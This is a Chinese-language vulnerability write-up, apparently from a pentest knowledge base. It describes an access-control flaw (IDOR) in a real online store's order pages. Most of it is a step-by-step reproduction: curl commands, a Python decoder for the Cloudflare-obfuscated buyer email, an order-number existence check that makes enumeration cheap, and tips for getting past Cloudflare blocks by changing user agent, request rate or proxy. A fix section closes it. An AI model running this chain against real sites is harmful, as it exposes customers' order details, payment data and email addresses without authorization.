# HCTopup 商城 GET /orders/{订单号}?email={收件邮箱}：访问控制仅由 email 查询参数承担（零会话 IDOR）

## 一句话

订单详情页的访问控制完全由 URL 查询参数 `email` 承担，服务端不校验会话、Cookie、Token 或订单归属。
只要知道「订单号 + 该订单收件邮箱」，任何人都能在零账号、零会话状态下 200 读到该订单的完整详情
（金额、支付方式、商品明细、完整状态管线与运营内部备注）。

配套的无鉴权端点 `GET /dg/checked_success/{order_number}` 正好补齐这条链需要的两个输入：
**订单号存在性 oracle**（存在 = 200，不存在 = 500）与**该订单收件邮箱的 cfemail 密文**（首字节 XOR 解码即明文）。

```
GET /dg/checked_success/{订单号}   → 200/500 判定单号存在，并从 data-cfemail 解出收件邮箱
GET /orders/{订单号}?email={邮箱}  → 200 完整订单详情（金额/支付方式/商品/状态时间线）
```

CWE-639（Authorization Bypass Through User-Controlled Key）+ CWE-284（Improper Access Control）。

## 前置条件

- 零账号、零 Cookie、零 Token。
- 一个**真实存在**的订单号，格式 `YYYYMMDD` + 5 位数字（约 10^5/天空间）。
- 该订单的收件邮箱：可由 `/dg/checked_success/{订单号}` 页面里的 `data-cfemail` 解码得到（见 kb#961）。
- UA 用普通浏览器串；站点在 Cloudflare 后面，被挑战时降频/换出口。

**通道注意（与多数站相反）**：本目标直连 CF 边缘 IPv4/IPv6 均 403 / 548B，源站直连 000 超时；
实测可用通道是平台流量出口（`http_proxy 127.0.0.1:8788`，CF 边缘 `...-EWR`）。
所以遇到 403/000 **不要立刻判阴性**，先换通道做正控。

## 复现步骤

### 0) 存在性 oracle：负半侧

```bash
B=https://store.<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -4 -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$B/dg/checked_success/1999010199999"
# 期望 HTTP/2 500 / ~6636B，正文 <title>Server Error</title>（Laravel 通用错误页）
```

同前缀邻号（±1、±2…）与随机 5 位号实测全部 500 / 6636B，响应 2.2~3.5s；
**存在单号**则 200 / 130303~130670B 且必然渲染 `Email Confirmed Successfully`。
200 与 500 严格区分单号是否存在 ⇒ oracle 双向成立。未做大规模枚举，只证明可用。

### 1) 第 1 跳：取收件邮箱

```bash
curl -sS -4 -A "$UA" "$B/dg/checked_success/<真实单号>" -o dg.html -w '%{http_code} %{size_download}\n'
# 期望 200 / ~130KB，正文含 <h1>Email Confirmed Successfully</h1> 与 data-cfemail="..."
python3 - <<'EOF'
import re
h = open('dg.html', encoding='utf-8', errors='ignore').read()
for m in set(re.findall(r'data-cfemail="([0-9a-f]+)"', h)):
    b = bytes.fromhex(m); k = b[0]
    print(''.join(chr(c ^ k) for c in b[1:]))
EOF
# → <REDACTED_EMAIL>（实测与该订单 Order Confirmation Email 的收件人完全一致，非占位符）
```

### 2) 第 2 跳（核心）：仅凭订单号 + 邮箱读完整订单

```bash
curl -sS -4 -A "$UA" -D hdr.txt \
  "$B/orders/<真实单号>?email=<urlencode 邮箱>" -o ord.html -w '%{http_code} %{size_download}\n'
# 期望 200 / ~130493B
grep -E 'Order Number|Order Date|State|Order Amount|Payment Method|Order Items|Order Status' ord.html
```

实测渲染内容（结构，供判据）：

```
Order Number   <YYYYMMDD + 5位>
Order Date     2026-11-09 19:20:52
State          Cancelled
Order Amount   $0.00
Payment Method HC Wallet
Order Items    Google Play US - Google PLAY: Google PLAY 5$;  $0.00 x 1 = $0.00
Order Status   Unpaid 19:20:52 → Paid 19:25:05 → Completed「Customer confirm received package」19:50:20
               → Cancelled「<运营内部风控备注>」次日 07:57:32
```

响应头会新发 `XSRF-TOKEN` / 会话 Cookie —— 说明请求本身无身份，是服务端给它新建的匿名会话。

### 3) 负控（必做）

```bash
# 错邮箱 → 404 / 0B（证明 email 是实质校验点，不是无条件返回）
curl -sS -4 -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$B/orders/<真实单号>?email=attacker%40example.com"
# 不带 email → 200 / 0B（空体静默拒绝，不跳登录页 ⇒ 与会话完全解耦）
curl -sS -4 -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$B/orders/<真实单号>"
# 不存在单号 + 任意 email → 404 / 0B
curl -sS -4 -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$B/orders/1999010199999?email=a%40b.com"
```

### 4) 可复现性

换第二个、第三个真实订单号，同样 200 + 全量详情。实测三单形态各异（$0.00 Google Play ×2、
$2.31 / Valorant MY $0.77 × 3 / Payssion pay），均能读到，排除单例或缓存。

## 判据表

| 响应 | 语义 |
|---|---|
| 200 + ~130KB，含 Order Number / Order Status 管线 | **读单成立** |
| 404 + 0B | email 不匹配，或订单号不存在 |
| 200 + 0B | 缺 email 参数，静默拒绝（与会话无关的又一证据） |
| 403 / CF 挑战页 | 被边缘层拦：换 UA、降频、换出口 |
| 200 且任意 email 都给详情 | 该站连 email 都不校验（更严重，需改描述口径） |

**成立三条件**：① 零 Cookie 的 `/orders/{号}?email=` 返回 200 且正文含订单金额/商品/状态管线；
② 换错 email 返回 404 或 0B（证明 email 确实是校验点）；③ 换 2~3 个真实单号可重复。

## 失败常见原因

- **404 且 0B**：email 不匹配（含大小写/空格差异）或单号不存在。email 必须 URL 编码，`@` → `%40`。
- **200 且 0B**：漏了 `email` 参数 —— 这是静默拒绝，不是漏洞成立。
- **403 / 548B**：直连 CF 边缘被拦。该站点需要走能拿到 200 的出口（实测平台 http_proxy 可用）。
- **单号格式不符**：必须 `YYYYMMDD` + 5 位数字；邻号/随机号应稳定 500（/dg）或 404（/orders）。
- **站点已修**：后端改为按登录会话 + order.user_id 校验后，端点会变 302/401，本条即失效。

## 影响与边界（别夸大）

- **泄露订单 PII 与交易信息**：订单金额、支付方式、商品 SKU/单价/数量、收件邮箱、完整状态时间线。
- **泄露运营内部情报**：状态管线里的系统备注是运营内部文案（实测含「运营取消：0元商品漏洞欺诈订单（<日期> 安全处置）」
  「用户在邮件里确认订单」），外部可直接读到站点风控发现时间与处置口径。
- **订单号可枚举**：`/dg` 的 200/500 分叉 + 日期前缀使枚举成本很低（约 10^5/天）。
- **未取得 CDKEY / 兑换凭证明文**：三个订单详情页对 `cdkey|card_code|serial|redeem|voucher` grep 均 0 命中；
  `/dg` 的确认动作也未触发兑换码投递。**本条是订单读取，不是获卡**。
- **跨用户未直测**：本轮 5 个订单全部归属本任务自有邮箱；判「可读他人订单」的依据是端点零 Cookie 返回 200
  且带登录 Cookie 请求同一 URL 亦 200（正文差异仅侧栏用户名），未见任何归属绑定。
  若该端点实际存在隐藏归属校验（如仅对特定邮箱域放行），跨用户部分不成立。
- **站点已处置**：相关零元单已被运营取消，不主张零元获卡当前可用。

## 与 kb#961 的分工（同一链路的第 1 跳与第 2 跳）

- **kb#961**（hctopup-dg-checked-success-unauth-order-email-confirm-pii）：`/dg/checked_success/{订单号}` 端点本身
  —— 零鉴权替任意订单完成邮箱确认 + cfemail 回显 + 订单号存在性 oracle。
- **本条**：`/orders/{订单号}?email=` 的订单详情读取 —— email 查询参数即唯一访问凭证，带出完整订单对象。
两条互补，同一目标上按 0→1→2 顺次执行，不要重复登记。

## 修复面

订单详情必须绑定会话与订单归属（登录用户 + `order.user_id` 比对）；`email` 只能作为附加校验，不能作为唯一凭证。
`/dg/checked_success/{订单号}` 需一次性、带签名/过期的 token 且绑定发信对象，并做幂等控制。